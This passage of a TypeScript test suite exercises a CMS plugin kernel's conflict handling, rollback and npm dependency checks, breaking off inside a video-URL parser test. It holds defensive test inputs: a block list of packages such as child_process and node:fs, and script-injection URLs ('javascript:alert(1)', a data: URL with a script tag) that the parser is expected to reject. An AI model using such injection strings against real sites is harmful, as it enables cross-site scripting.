  assert.equal(kernel.getPendingActivationNotice(), null);

  // Deactivate non-core plugins to test targeted scenarios cleanly
  await kernel.deactivatePluginsBatch(
    kernel.getSnapshot().enabledPlugins.filter((id) => id !== CORE_PRO_PLUGIN_ID)
  );

  // 2. Similar functionality detection: two competing announcement banner plugins
  kernel.registerPlugin({
    manifest: {
      id: 'user-promo-banner-a',
      name: 'Top Promo Announcement Bar',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder A',
      description: 'Displays a dismissible announcement banner across the header.',
      permissions: ['ui:slots'],
    },
    onActivate(api) {
      api.ui.registerSlot('frontend.header', DummyView, { priority: 10 });
    },
  });
  kernel.registerPlugin({
    manifest: {
      id: 'user-promo-banner-b',
      name: 'Notice Strip Announcement Banner',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder B',
      description: 'Shows an announcement bar ribbon above site content.',
      permissions: ['ui:slots'],
    },
    onActivate(api) {
      api.ui.registerSlot('frontend.header', DummyView, { priority: 12 });
    },
  });

  assert.equal(await kernel.activatePlugin('user-promo-banner-a'), true);
  assert.equal(kernel.getPendingActivationNotice(), null);

  // Zero-side-effect dry-run preflight detects the overlap without mutating live slots
  const slotCountBefore = kernel.getSlotsByName('frontend.header').length;
  const preview = await kernel.previewPluginActivation('user-promo-banner-b');
  assert.equal(preview.allowed, false);
  assert.ok(preview.blockingIssues.some((i) => i.kind === 'similar-functionality'));
  assert.equal(preview.canSmartCoexist, true);
  assert.equal(preview.canReplaceConflicts, true);
  assert.equal(kernel.getSlotsByName('frontend.header').length, slotCountBefore);
  assert.equal(kernel.getPendingActivationNotice()?.kind, 'preflight');
  kernel.dismissActivationNotice();
  assert.equal(kernel.getPendingActivationNotice(), null);

  // Direct activation blocks, rolls back completely, and opens single pop-up notice
  assert.equal(await kernel.activatePlugin('user-promo-banner-b'), false);
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('user-promo-banner-b'), false);
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('user-promo-banner-a'), true);
  assert.equal(kernel.disposal.getCount('user-promo-banner-b'), 0);
  const simNotice = kernel.getPendingActivationNotice();
  assert.ok(simNotice && simNotice.kind === 'single');
  assert.equal(simNotice.primary?.pluginId, 'user-promo-banner-b');
  assert.ok(simNotice.primary?.conflictingPluginIds.includes('user-promo-banner-a'));
  assert.equal(simNotice.primary?.canSmartCoexist, true);
  assert.equal(simNotice.primary?.canReplaceConflicts, true);

  // Smart Coexist activates both safely side-by-side and clears notice
  assert.equal(
    await kernel.activatePlugin('user-promo-banner-b', { resolution: 'smart-coexist' }),
    true
  );
  assert.ok(kernel.getSnapshot().enabledPlugins.includes('user-promo-banner-a'));
  assert.ok(kernel.getSnapshot().enabledPlugins.includes('user-promo-banner-b'));
  assert.equal(kernel.getPendingActivationNotice(), null);

  // Replace Conflicting Plugin swaps banner-a out cleanly when re-activating banner-b
  await kernel.deactivatePlugin('user-promo-banner-b');
  assert.equal(
    await kernel.activatePlugin('user-promo-banner-b', { resolution: 'replace-conflicts' }),
    true
  );
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('user-promo-banner-a'), false);
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('user-promo-banner-b'), true);

  // 3. Protected Core Pro admin route & equal-priority duplicate route block + auto-remap on smart-coexist
  kernel.registerPlugin({
    manifest: {
      id: 'user-core-hijack',
      name: 'User Core Hijack',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder C',
      description: 'Attempts to register /admin/content.',
      permissions: ['routes:admin'],
    },
    onActivate(api) {
      api.routes.registerAdminRoute({
        id: 'hijack-content',
        path: '/admin/content',
        title: 'Override Content',
        Component: DummyView,
      });
    },
  });
  assert.equal(await kernel.activatePlugin('user-core-hijack'), false);
  assert.ok(
    kernel
      .getPendingActivationNotice()
      ?.primary?.blockingIssues.some((i) => i.kind === 'core-route-protected')
  );
  assert.equal(
    await kernel.activatePlugin('user-core-hijack', { resolution: 'smart-coexist' }),
    true
  );
  assert.ok(
    kernel
      .getSnapshot()
      .adminRoutes.some(
        (r) =>
          r.registeredBy === 'user-core-hijack' &&
          r.path === '/admin/ext/user-core-hijack/hijack-content'
      )
  );

  kernel.registerPlugin({
    manifest: {
      id: 'user-tool-one',
      name: 'User Tool One',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder D',
      description: 'Registers /admin/custom-tool with priority 10.',
      permissions: ['routes:admin'],
    },
    onActivate(api) {
      api.routes.registerAdminRoute({
        id: 'tool',
        path: '/admin/custom-tool',
        title: 'Tool One',
        priority: 10,
        Component: DummyView,
      });
    },
  });
  kernel.registerPlugin({
    manifest: {
      id: 'user-tool-two',
      name: 'User Tool Two',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder E',
      description: 'Registers duplicate /admin/custom-tool with equal priority 10.',
      permissions: ['routes:admin'],
    },
    onActivate(api) {
      api.routes.registerAdminRoute({
        id: 'tool',
        path: '/admin/custom-tool',
        title: 'Tool Two',
        priority: 10,
        Component: DummyView,
      });
    },
  });
  assert.equal(await kernel.activatePlugin('user-tool-one'), true);
  assert.equal(await kernel.activatePlugin('user-tool-two'), false);
  assert.ok(
    kernel
      .getPendingActivationNotice()
      ?.primary?.blockingIssues.some((i) => i.kind === 'route-conflict')
  );
  assert.equal(
    await kernel.activatePlugin('user-tool-two', { resolution: 'smart-coexist' }),
    true
  );
  assert.ok(
    kernel
      .getSnapshot()
      .adminRoutes.some(
        (r) => r.registeredBy === 'user-tool-two' && r.path === '/admin/ext/user-tool-two/tool'
      )
  );

  // 4. Duplicate command keyboard shortcut is auto-stripped while command stays searchable
  kernel.registerPlugin({
    manifest: {
      id: 'user-cmd-a',
      name: 'User Cmd A',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder F',
      description: 'Registers shortcut G Z.',
      permissions: ['commands:register'],
    },
    onActivate(api) {
      api.commands.registerCommand({ id: 'open-a', label: 'Open Alpha', shortcut: 'G Z', action: () => {} });
    },
  });
  kernel.registerPlugin({
    manifest: {
      id: 'user-cmd-b',
      name: 'User Cmd B',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder G',
      description: 'Registers colliding shortcut g z.',
      permissions: ['commands:register'],
    },
    onActivate(api) {
      api.commands.registerCommand({ id: 'open-b', label: 'Open Beta', shortcut: 'g z', action: () => {} });
    },
  });
  assert.equal(await kernel.activatePlugin('user-cmd-a'), true);
  assert.equal(await kernel.activatePlugin('user-cmd-b'), true);
  const cmdSnap = kernel.getSnapshot();
  assert.equal(cmdSnap.commands.find((c) => c.registeredBy === 'user-cmd-a')?.shortcut, 'G Z');
  const cmdB = cmdSnap.commands.find((c) => c.registeredBy === 'user-cmd-b');
  assert.ok(cmdB, 'Second command must remain registered in Command Palette');
  assert.equal(cmdB.shortcut, undefined, 'Colliding shortcut must be stripped automatically');
  assert.ok(cmdSnap.registryCollisions.some((c) => c.kind === 'shortcut' && c.incomingPluginId === 'user-cmd-b'));

  // 5. Runtime crash & permission error classify accurately, roll back 100%, and forbid smart-coexist
  kernel.registerPlugin({
    manifest: {
      id: 'user-crash-on-boot',
      name: 'User Crash On Boot',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder H',
      description: 'Throws during activation after registering a slot.',
      permissions: ['ui:slots'],
    },
    onActivate(api) {
      api.ui.registerSlot('frontend.footer', DummyView);
      throw new Error('Unexpected null reference during boot');
    },
  });
  assert.equal(await kernel.activatePlugin('user-crash-on-boot'), false);
  assert.equal(kernel.disposal.getCount('user-crash-on-boot'), 0);
  const crashNotice = kernel.getPendingActivationNotice();
  assert.equal(crashNotice?.primary?.blockingIssues[0]?.kind, 'runtime-error');
  assert.equal(crashNotice?.primary?.canSmartCoexist, false);

  kernel.registerPlugin({
    manifest: {
      id: 'user-missing-perm',
      name: 'User Missing Perm',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder I',
      description: 'Calls ui.registerSlot without declaring ui:slots.',
      permissions: [],
    },
    onActivate(api) {
      api.ui.registerSlot('frontend.footer', DummyView);
    },
  });
  assert.equal(await kernel.activatePlugin('user-missing-perm'), false);
  const permNotice = kernel.getPendingActivationNotice();
  assert.equal(permNotice?.primary?.blockingIssues[0]?.kind, 'permission-error');
  assert.equal(permNotice?.primary?.canSmartCoexist, false);

  // 6. Strict-block mode halts duplicate block keys with pop-up notice
  await kernel.updatePluginSettings(CORE_PRO_PLUGIN_ID, {
    ...kernel.getSnapshot().pluginSettings[CORE_PRO_PLUGIN_ID],
    conflictResolutionMode: 'strict-block',
  });
  kernel.registerPlugin({
    manifest: {
      id: 'user-strict-blk-a',
      name: 'Strict Block A',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder J',
      description: 'Registers promo-card block.',
      permissions: ['editor:blocks'],
    },
    onActivate(api) {
      api.editor.registerBlock({
        type: 'promo-card',
        label: 'Promo Card A',
        category: 'plugin',
        defaultData: {},
        EditorComponent: DummyView,
        RenderComponent: DummyView,
      });
    },
  });
  kernel.registerPlugin({
    manifest: {
      id: 'user-strict-blk-b',
      name: 'Strict Block B',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder K',
      description: 'Also registers promo-card block.',
      permissions: ['editor:blocks'],
    },
    onActivate(api) {
      api.editor.registerBlock({
        type: 'promo-card',
        label: 'Promo Card B',
        category: 'plugin',
        defaultData: {},
        EditorComponent: DummyView,
        RenderComponent: DummyView,
      });
    },
  });
  assert.equal(await kernel.activatePlugin('user-strict-blk-a'), true);
  assert.equal(await kernel.activatePlugin('user-strict-blk-b'), false);
  assert.ok(
    kernel
      .getPendingActivationNotice()
      ?.primary?.blockingIssues.some((i) => i.kind === 'registry-collision')
  );

  // Restore smart mode and verify batch activation isolates conflicting + crashing plugins cleanly
  await kernel.updatePluginSettings(CORE_PRO_PLUGIN_ID, {
    ...kernel.getSnapshot().pluginSettings[CORE_PRO_PLUGIN_ID],
    conflictResolutionMode: 'smart',
  });
  kernel.dismissActivationNotice();

  kernel.registerPlugin({
    manifest: {
      id: 'user-clean-helper',
      name: 'User Clean Helper',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Builder L',
      description: 'Simple healthy footer helper widget.',
      permissions: ['ui:slots'],
    },
    onActivate(api) {
      api.ui.registerSlot('frontend.footer', DummyView, { priority: 50 });
    },
  });

  const mixedBatch = await kernel.activatePluginsBatch([
    'user-clean-helper',
    'user-promo-banner-a', // competes with active user-promo-banner-b
    'user-crash-on-boot', // throws runtime error
  ]);
  assert.ok(mixedBatch.activated.includes('user-clean-helper'));
  assert.equal(mixedBatch.blocked.length, 2);
  const batchNotice = kernel.getPendingActivationNotice();
  assert.ok(batchNotice && batchNotice.kind === 'batch');
  assert.equal(batchNotice.batchBlocked?.length, 2);
  assert.ok(kernel.getSnapshot().enabledPlugins.includes('user-clean-helper'));
  assert.ok(kernel.getSnapshot().enabledPlugins.includes('user-promo-banner-b'));
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('user-promo-banner-a'), false);
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('user-crash-on-boot'), false);
});

test('49. Core Pro Verified Local NPM Library Bridge resolves bundled & lazy host packages safely and blocks unsafe/mismatched deps with pop-up notices', async () => {
  const { coreProPlugin, CORE_PRO_PLUGIN_ID, CORE_PRO_SECTIONS } = await import(
    '../../modules/core-pro'
  );
  const { checkPluginCompliance } = await import('../compliance');
  const {
    BUILTIN_NPM_LIBRARIES_META,
    auditPluginSourceCode,
    createMockPluginAPI,
    isBlockedNpmPackage,
    isNpmRangeSatisfied,
    testValdevraPlugin,
    verifyExtensionBeforeInstall,
  } = await import('../../sdk');
  const { buildAllInOneSdkApiPrompt, buildPluginSpecialistPrompt } = await import(
    '../../components/admin/docs/aiPromptBuilders'
  );

  // 1. Core Pro exposes the npm-libraries rail section & 9 bundled offline-safe packages
  assert.ok(CORE_PRO_SECTIONS.some((s) => s.id === 'npm-libraries' && s.icon === 'Package'));
  assert.equal(BUILTIN_NPM_LIBRARIES_META.length, 9);
  assert.ok(STANDARD_PLUGIN_API_DOCS.some((d) => d.id === 'npm-libraries' && d.namespace === 'api.libs'));
  assert.ok(buildAllInOneSdkApiPrompt().includes('api.libs'));
  assert.ok(buildPluginSpecialistPrompt().includes('manifest.npmDependencies'));

  // SemVer helper sanity checks
  assert.equal(isNpmRangeSatisfied('4.6.7', '^4.0.0'), true);
  assert.equal(isNpmRangeSatisfied('4.6.7', '^3.0.0'), false);
  assert.equal(isNpmRangeSatisfied('2.1.1', '~2.1.0'), true);
  assert.equal(isNpmRangeSatisfied('2.1.1', '>=2.0.0 <3.0.0'), true);
  assert.equal(isNpmRangeSatisfied('5.1.0', '4.x || 5.x'), true);

  // Security blocklist helper checks
  assert.equal(isBlockedNpmPackage('axios').blocked, true);
  assert.equal(isBlockedNpmPackage('node:fs').blocked, true);
  assert.equal(isBlockedNpmPackage('child_process').blocked, true);
  assert.equal(isBlockedNpmPackage('@google/genai').blocked, true);
  assert.equal(isBlockedNpmPackage('next').blocked, true);
  assert.equal(isBlockedNpmPackage('zod').blocked, false);

  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  kernel.registerPlugin(coreProPlugin);
  await kernel.boot();
  await kernel.activatePlugin(CORE_PRO_PLUGIN_ID);

  // 2. All 9 bundled libraries pass live self-tests
  const selfTests = await kernel.testAllEnabledNpmLibraries();
  assert.equal(selfTests.length, 9);
  for (const res of selfTests) {
    assert.equal(res.ok, true, `Expected ${res.name} self-test to pass: ${res.message}`);
    assert.ok(res.exportCount > 0, `Expected ${res.name} to expose exports`);
  }

  // 3. Real plugin resolves all 9 bundled npm libraries synchronously & asynchronously
  const resolvedValues: Record<string, unknown> = {};
  kernel.registerPlugin({
    manifest: {
      id: 'npm-all-nine-plugin',
      name: 'NPM All Nine Consumer',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Valdevra QA',
      description: 'Exercises every bundled local npm library via api.libs.',
      permissions: ['services:register'],
      npmDependencies: {
        react: '^19.0.0',
        'react-dom': '^19.0.0',
        zod: '^4.0.0',
        'lucide-react': '^0.553.0',
        clsx: '^2.1.0',
        'tailwind-merge': '^3.0.0',
        'class-variance-authority': '^0.7.0',
        zustand: '^5.0.0',
        'motion/react': '^12.0.0',
      },
    },
    async onActivate(api) {
      assert.equal(api.libs.has('zod'), true);
      assert.equal(api.libs.isDeclared('zod'), true);
      assert.equal(api.libs.list().length, 9);
      assert.ok(api.libs.getMeta('clsx')?.version);
      assert.equal(api.libs.checkCompatibility({ zod: '^4.0.0' }).compatible, true);

      const reactMod = api.libs.require<{ createElement: unknown }>('react');
      const reactDomMod = api.libs.require<{ version?: string }>('react-dom');
      const zodMod = api.libs.require<{ z: { object: (s: Record<string, unknown>) => { parse: (v: unknown) => { ok: string } }; string: () => unknown } }>('zod');
      const clsxMod = api.libs.require<{ clsx: (...args: unknown[]) => string }>('clsx');
      const twMergeMod = api.libs.require<{ twMerge: (...args: string[]) => string }>('tailwind-merge');
      const cvaMod = api.libs.require<{ cva: (base: string, cfg?: unknown) => () => string }>('class-variance-authority');
      const zustandMod = api.libs.require<{ createStore: <T>(init: () => T) => { getState: () => T } }>('zustand');
      const lucideMod = await api.libs.load<{ Package?: unknown }>('lucide-react');
      const motionMod = await api.libs.load<{ motion?: unknown }>('motion/react');

      resolvedValues.react = typeof reactMod.createElement;
      resolvedValues.reactDom = Boolean(reactDomMod);
      resolvedValues.zod = zodMod.z.object({ ok: zodMod.z.string() }).parse({ ok: 'valid' }).ok;
      resolvedValues.clsx = clsxMod.clsx('p-2', false && 'hidden', 'text-xs');
      resolvedValues.twMerge = twMergeMod.twMerge('px-2 px-4 text-sm');
      resolvedValues.cva = cvaMod.cva('inline-flex items-center')();
      resolvedValues.zustand = zustandMod.createStore(() => ({ count: 42 })).getState().count;
      resolvedValues.lucide = Boolean(lucideMod.Package);
      resolvedValues.motion = Boolean(motionMod.motion);
    },
  });

  assert.equal(await kernel.activatePlugin('npm-all-nine-plugin'), true);
  assert.equal(resolvedValues.react, 'function');
  assert.equal(resolvedValues.reactDom, true);
  assert.equal(resolvedValues.zod, 'valid');
  assert.equal(resolvedValues.clsx, 'p-2 text-xs');
  assert.equal(resolvedValues.twMerge, 'px-4 text-sm');
  assert.equal(resolvedValues.cva, 'inline-flex items-center');
  assert.equal(resolvedValues.zustand, 42);
  assert.equal(resolvedValues.lucide, true);
  assert.equal(resolvedValues.motion, true);

  // Consumer telemetry updates while active and cleans up on deactivate
  const activeReport = kernel.getNpmLibrariesReport();
  assert.equal(activeReport.activeConsumerCount, 1);
  assert.ok(activeReport.totalResolutions >= 9);
  const zodRowActive = activeReport.libraries.find((l) => l.name === 'zod');
  assert.ok(zodRowActive?.consumers.includes('npm-all-nine-plugin'));
  assert.ok(zodRowActive?.declaredBy.includes('npm-all-nine-plugin'));

  await kernel.deactivatePlugin('npm-all-nine-plugin');
  const afterDeactivateReport = kernel.getNpmLibrariesReport();
  assert.equal(afterDeactivateReport.activeConsumerCount, 0);
  const zodRowInactive = afterDeactivateReport.libraries.find((l) => l.name === 'zod');
  assert.equal(zodRowInactive?.consumers.includes('npm-all-nine-plugin'), false);

  // 4. Custom lazy async host npm library registration + core-bundled protection
  assert.throws(
    () =>
      kernel.registerNpmLibrary({
        name: 'axios',
        version: '1.7.0',
        category: 'utilities',
        summary: 'Blocked HTTP client',
        license: 'MIT',
        exportsPreview: ['get'],
        exampleSnippet: '',
        load: () => ({}),
      }),
    /VALDEVRA_NPM_LIBRARY_BLOCKED|Blocked/i
  );

  let lazyLoaderCalls = 0;
  kernel.registerNpmLibrary({
    name: 'acme-math-utils',
    version: '1.4.2',
    category: 'utilities',
    summary: 'Custom lazy host math utilities.',
    license: 'MIT',
    exportsPreview: ['double'],
    exampleSnippet: "const { double } = await api.libs.load('acme-math-utils');",
    load: async () => {
      lazyLoaderCalls += 1;
      return { double: (n: number) => n * 2 };
    },
  });

  let syncBeforeLoadErr = '';
  let lazyResult = 0;
  kernel.registerPlugin({
    manifest: {
      id: 'npm-lazy-host-consumer',
      name: 'Lazy Host Consumer',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Valdevra QA',
      description: 'Loads a lazy host-registered library via api.libs.load().',
      permissions: [],
      npmDependencies: { 'acme-math-utils': '^1.4.0' },
    },
    async onActivate(api) {
      try {
        api.libs.require('acme-math-utils');
      } catch (err) {
        syncBeforeLoadErr = err instanceof Error ? err.message : String(err);
      }
      const mod = await api.libs.load<{ double: (n: number) => number }>('acme-math-utils');
      const modCached = await api.libs.load<{ double: (n: number) => number }>('acme-math-utils');
      assert.equal(modCached.double(3), 6);
      lazyResult = mod.double(21);
      // Cached subsequent synchronous require succeeds
      assert.equal(api.libs.require<{ double: (n: number) => number }>('acme-math-utils').double(5), 10);
    },
  });
  assert.equal(await kernel.activatePlugin('npm-lazy-host-consumer'), true);
  assert.ok(syncBeforeLoadErr.toLowerCase().includes('load'));
  assert.equal(lazyResult, 42);
  // Shadow sandbox probe (dryRun: true) does not mutate live cache, so loader runs once in dry-run + once live (never on cached repeat)
  assert.equal(lazyLoaderCalls, 2);

  await kernel.deactivatePlugin('npm-lazy-host-consumer');
  assert.throws(() => kernel.unregisterNpmLibrary('zod'), /cannot be removed/i); // core-bundled cannot be removed
  assert.equal(kernel.unregisterNpmLibrary('acme-math-utils'), true);

  // 5. Blocked, SemVer-mismatched, missing, and admin-disabled npm libs block activation with pop-up notice
  kernel.registerPlugin({
    manifest: {
      id: 'npm-blocked-pkg-plugin',
      name: 'Blocked Package Plugin',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Valdevra QA',
      description: 'Declares forbidden axios package.',
      permissions: [],
      npmDependencies: { axios: '^1.7.0' },
    },
    onActivate() {},
  });
  kernel.dismissActivationNotice();
  assert.equal(await kernel.activatePlugin('npm-blocked-pkg-plugin'), false);
  assert.ok(
    kernel
      .getPendingActivationNotice()
      ?.primary?.blockingIssues.some((i) => i.kind === 'npm-library-blocked')
  );

  // Compliance check, source auditor, and Gate 4 pre-install verification reject blocked packages
  const blockedCompliance = checkPluginCompliance({
    manifest: {
      id: 'npm-blocked-pkg-plugin',
      name: 'Blocked Package Plugin',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Valdevra QA',
      description: 'Declares forbidden node:fs package.',
      permissions: [],
      npmDependencies: { 'node:fs': '*' },
    },
    onActivate() {},
  });
  assert.equal(blockedCompliance.valid, false);

  const srcAudit = auditPluginSourceCode(
    [
      {
        relativePath: 'src/plugins/npm-blocked-pkg-plugin/index.ts',
        content: "import { readFileSync } from 'node:fs';\nexport const x = readFileSync;",
      },
    ],
    []
  );
  assert.equal(srcAudit.valid, false);
  assert.ok(srcAudit.findings.some((f) => f.severity === 'error'));

  const blockedVerify = await verifyExtensionBeforeInstall({
    expectedKind: 'plugin',
    packageInput: {
      packageFormat: 'valdevra-external-plugin',
      manifest: {
        id: 'npm-blocked-upload',
        name: 'Blocked Upload',
        version: '1.0.0',
        apiVersion: API_VERSION,
        author: 'Valdevra QA',
        description: 'Requests blocked network client.',
        permissions: [],
        npmDependencies: { axios: '^1.7.0' },
      },
    },
  });
  assert.equal(blockedVerify.valid, false);

  // SemVer mismatch
  kernel.registerPlugin({
    manifest: {
      id: 'npm-semver-mismatch-plugin',
      name: 'SemVer Mismatch Plugin',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Valdevra QA',
      description: 'Requires zod v3 when v4 is bundled.',
      permissions: [],
      npmDependencies: { zod: '^3.0.0' },
    },
    onActivate() {},
  });
  kernel.dismissActivationNotice();
  assert.equal(await kernel.activatePlugin('npm-semver-mismatch-plugin'), false);
  assert.ok(
    kernel
      .getPendingActivationNotice()
      ?.primary?.blockingIssues.some((i) => i.kind === 'npm-library-version-mismatch')
  );

  // Missing unbundled library
  kernel.registerPlugin({
    manifest: {
      id: 'npm-missing-pkg-plugin',
      name: 'Missing Package Plugin',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Valdevra QA',
      description: 'Requires unbundled three package.',
      permissions: [],
      npmDependencies: { three: '^0.170.0' },
    },
    onActivate() {},
  });
  kernel.dismissActivationNotice();
  assert.equal(await kernel.activatePlugin('npm-missing-pkg-plugin'), false);
  assert.ok(
    kernel
      .getPendingActivationNotice()
      ?.primary?.blockingIssues.some((i) => i.kind === 'npm-library-missing')
  );

  // Admin-disabled library blocks activation cleanly until re-enabled (and locked react stays protected)
  assert.equal(await kernel.setNpmLibraryEnabled('react', false), false);
  assert.equal(await kernel.setNpmLibraryEnabled('zustand', false), true);
  kernel.registerPlugin({
    manifest: {
      id: 'npm-zustand-plugin',
      name: 'Zustand Consumer',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Valdevra QA',
      description: 'Depends on zustand state library.',
      permissions: [],
      npmDependencies: { zustand: '^5.0.0' },
    },
    onActivate(api) {
      assert.ok(api.libs.require('zustand'));
    },
  });
  kernel.dismissActivationNotice();
  assert.equal(await kernel.activatePlugin('npm-zustand-plugin'), false);
  assert.ok(
    kernel
      .getPendingActivationNotice()
      ?.primary?.blockingIssues.some((i) => i.kind === 'npm-library-missing')
  );
  assert.equal(await kernel.setNpmLibraryEnabled('zustand', true), true);
  assert.equal(await kernel.activatePlugin('npm-zustand-plugin'), true);
  await kernel.deactivatePlugin('npm-zustand-plugin');

  // 6. Strict manifest declaration policy rejects undeclared api.libs.require() calls
  await kernel.updatePluginSettings(CORE_PRO_PLUGIN_ID, {
    ...kernel.getSnapshot().pluginSettings[CORE_PRO_PLUGIN_ID],
    requireDeclaredNpmDependencies: true,
  });
  kernel.registerPlugin({
    manifest: {
      id: 'npm-undeclared-plugin',
      name: 'Undeclared Consumer',
      version: '1.0.0',
      apiVersion: API_VERSION,
      author: 'Valdevra QA',
      description: 'Calls api.libs.require(clsx) without declaring it.',
      permissions: [],
    },
    onActivate(api) {
      api.libs.require('clsx');
    },
  });
  kernel.dismissActivationNotice();
  assert.equal(await kernel.activatePlugin('npm-undeclared-plugin'), false);
  const undeclaredNotice = kernel.getPendingActivationNotice();
  assert.ok(undeclaredNotice?.primary?.blockingIssues.length);

  // 7. Zero-core testing SDK harness exposes api.libs with real zod + custom mock overrides
  const mockEnv = createMockPluginAPI({
    declaredNpmDependencies: { zod: '^4.0.0', 'demo-lib': '^1.0.0' },
    npmLibraries: { 'demo-lib': { version: '1.0.0', module: { greet: (n: string) => `hi ${n}` } } },
    requireDeclaredNpmDependencies: true,
  });
  assert.equal(mockEnv.api.libs.has('zod'), true);
  assert.equal(
    mockEnv.api.libs.require<{ greet: (n: string) => string }>('demo-lib').greet('pro'),
    'hi pro'
  );
  const harnessSession = await testValdevraPlugin(
    {
      manifest: {
        id: 'npm-harness-plugin',
        name: 'Harness Consumer',
        version: '1.0.0',
        apiVersion: API_VERSION,
        author: 'Valdevra QA',
        description: 'Tests api.libs inside testValdevraPlugin.',
        permissions: [],
        npmDependencies: { zod: '^4.0.0' },
      },
      onActivate(api) {
        const zodMod = api.libs.require<{ z: { string: () => { parse: (v: unknown) => string } } }>('zod');
        assert.equal(zodMod.z.string().parse('ok'), 'ok');
      },
    },
    { requireDeclaredNpmDependencies: true }
  );
  assert.equal(harnessSession.validation.valid, true);
  await harnessSession.deactivate();
});

test('50. Valdevra CineReview Pro passes SDK/WCAG compliance, 10 niche presets, official social video parsing, multi-store offers, and Social Video block', async () => {
  const {
    REVIEW_NICHE_PRESETS,
    auditThemeTokens,
    parseSocialVideoUrl,
    resolveEntryReviewData,
    resolveReviewCoverImage,
    validateExternalTheme,
  } = await import('@cmsvaldevra/sdk');
  const { valdevraCineReviewTheme } = await import('@/src/themes/valdevra-cine-review');
  const { coreProPlugin, CORE_PRO_REGISTERED_BLOCKS } = await import('@/src/modules/core-pro');

  // 1. Theme SDK validation, compliance & WCAG AA contrast audit
  const extVal = validateExternalTheme(valdevraCineReviewTheme);
  assert.equal(extVal.valid, true, JSON.stringify(extVal.errors));
  const compliance = checkThemeCompliance(valdevraCineReviewTheme);
  assert.equal(compliance.valid, true, JSON.stringify(compliance.items));
  const tokenAudit = auditThemeTokens(valdevraCineReviewTheme.tokens);
  assert.equal(tokenAudit.valid, true, JSON.stringify(tokenAudit.findings));
  assert.equal(valdevraCineReviewTheme.manifest.supports.widgetAreas.length, 6);

  // 2. All 10 specialized review niche presets with 5 default criteria each
  assert.equal(REVIEW_NICHE_PRESETS.length, 10);
  const nicheIds = REVIEW_NICHE_PRESETS.map((p) => p.id);
  for (const expected of [
    'games',
    'movies',
    'electronics',
    'products',
    'audio',
    'software',
    'cameras',
    'books',
    'fitness',
    'home',
  ]) {
    assert.ok(nicheIds.includes(expected as (typeof nicheIds)[number]), `Missing preset: ${expected}`);
  }
  for (const preset of REVIEW_NICHE_PRESETS) {
    assert.equal(preset.defaultAspects.length, 5, `Preset ${preset.id} should have 5 default aspects`);
    assert.equal(preset.defaultGradient.length, 2);
  }

  // 3. Deterministic official social video URL parser (zero external fetch)
  const ytWatch = parseSocialVideoUrl('https://www.youtube.com/watch?v=aqz-KE-bpKQ');
  assert.equal(ytWatch.valid, true);
  assert.equal(ytWatch.platform, 'youtube');
  assert.equal(ytWatch.videoId, 'aqz-KE-bpKQ');
  assert.ok(ytWatch.embedUrl?.includes('youtube-nocookie.com/embed/aqz-KE-bpKQ'));
  assert.equal(ytWatch.autoThumbnailUrl, 'https://img.youtube.com/vi/aqz-KE-bpKQ/maxresdefault.jpg');

  const ytShort = parseSocialVideoUrl('https://youtu.be/YE7VzlLtp-4');
  assert.equal(ytShort.valid, true);
  assert.equal(ytShort.platform, 'youtube');
  assert.equal(ytShort.videoId, 'YE7VzlLtp-4');

  const ytShorts = parseSocialVideoUrl('https://www.youtube.com/shorts/dQw4w9WgXcQ');
  assert.equal(ytShorts.valid, true);
  assert.equal(ytShorts.platform, 'youtube');

  const vimeo = parseSocialVideoUrl('https://vimeo.com/76979871');
  assert.equal(vimeo.valid, true);
  assert.equal(vimeo.platform, 'vimeo');
  assert.equal(vimeo.autoThumbnailUrl, 'https://vumbnail.com/76979871.jpg');

  const fb = parseSocialVideoUrl('https://www.facebook.com/watch/?v=10153231379946729');
  assert.equal(fb.valid, true);
  assert.equal(fb.platform, 'facebook');

  const tiktok = parseSocialVideoUrl('https://www.tiktok.com/@creator/video/7123456789012345678');
  assert.equal(tiktok.valid, true);
  assert.equal(tiktok.platform, 'tiktok');

  const dm = parseSocialVideoUrl('https://www.dailymotion.com/video/x84sh87');
  assert.equal(dm.valid, true);
  assert.equal(dm.platform, 'dailymotion');
  assert.ok(dm.autoThumbnailUrl?.includes('dailymotion.com/thumbnail/video/x84sh87'));

  const twitch = parseSocialVideoUrl('https://www.twitch.tv/videos/1234567890');
  assert.equal(twitch.valid, true);
  assert.equal(twitch.platform, 'twitch');

  const mp4 = parseSocialVideoUrl('/assets/videos/demo.mp4');
  assert.equal(mp4.valid, true);
  assert.equal(mp4.isDirectVideo, true);

  // Unsafe / invalid URL rejection
  assert.equal(parseSocialVideoUrl('javascript:alert(1)').valid, false);
  assert.equal(parseSocialVideoUrl('data:text/html,<script>alert(1)</script>').valid, false);
  assert.equal(parseSocialVideoUrl('not-a-url').valid, false);

  // 4. resolveEntryReviewData defaults, auto-averaging, discount calculation, and multi-store offers
  const resolved = resolveEntryReviewData({
    featuredImage: '/assets/images/review_game_cyber_odyssey.jpg',
    reviewNiche: 'games',
    videoUrl: 'https://www.youtube.com/watch?v=aqz-KE-bpKQ',
    affiliateUrl: 'https://store.steampowered.com/',
    affiliatePrice: '$50.00',
    affiliateOriginalPrice: '$100.00',
